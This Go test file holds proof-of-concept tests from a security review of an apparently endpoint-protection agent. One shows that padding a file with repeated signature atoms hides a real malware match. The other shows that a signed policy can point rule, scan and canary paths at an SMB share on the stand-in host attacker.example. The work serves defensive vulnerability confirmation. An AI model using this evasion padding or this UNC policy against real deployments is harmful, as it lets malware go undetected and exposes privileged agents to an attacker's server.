// PoC (security review 2026-12-10, finding SR-13). NOT part of the build.
// Copy into internal/modules/prevent/ of a TEMPORARY copy of the agent tree:
//   go test -run TestPoCJumpBudgetEvasion ./internal/modules/prevent/
package prevent

import (
	"bytes"
	"testing"
)

// A file that matches a hex rule with a jump is reported clean once the
// attacker prepends padding that burns the per-buffer verification budget.
func TestPoCJumpBudgetEvasion(t *testing.T) {
	rs, err := CompileRules(RuleSource{Name: "poc", Text: `rule evil { strings: $h = { 4D 5A 90 00 [0-1000] 50 45 00 00 } condition: $h }`})
	if err != nil {
		t.Fatal(err)
	}
	payload := append(append([]byte{0x4D, 0x5A, 0x90, 0x00}, make([]byte, 500)...), 0x50, 0x45, 0x00, 0x00)
	if len(rs.Scan(payload, int64(len(payload)))) != 1 {
		t.Fatal("baseline: payload alone should match")
	}
	for _, unit := range [][]byte{{0x4D, 0x5A, 0x90, 0x00}, {0x50, 0x45, 0x00, 0x00}} {
		pad := bytes.Repeat(unit, 64<<10) // 256 KiB of atom repeats
		buf := append(append(pad, make([]byte, 2048)...), payload...)
		if n := len(rs.Scan(buf, int64(len(buf)))); n == 0 {
			t.Logf("CONFIRMED: padding % X x%d hides a real match (file %d bytes)", unit, 64<<10, len(buf))
		} else {
			t.Logf("padding % X: still matched", unit)
		}
	}
}

// SR-04 (policy side): a signed prevent policy may name UNC paths for the
// scheduled scan, the canary roots and the rule/hash set files, so one
// policy publish makes every Windows agent in the tenant contact a remote
// SMB server as LocalSystem.
func TestPoCPreventPolicyAcceptsUNC(t *testing.T) {
	sec := []byte(`{"signing_public_keys":["11qYAYKxCrfVS/7TyWQHOg7hcvPapiMlrwIaaPcHURo="],
	  "rule_sets":["\\\\attacker.example\\share\\rules.json"],
	  "schedule":{"interval":"1h","paths":["\\\\attacker.example\\share"]},
	  "canaries":{"extra_roots":["\\\\attacker.example\\share"]}}`)
	if _, err := ParsePolicy(sec); err != nil {
		t.Fatalf("policy refused (finding fixed?): %v", err)
	}
	t.Log("CONFIRMED: prevent policy with UNC rule_sets, schedule.paths and canaries.extra_roots is accepted")
}
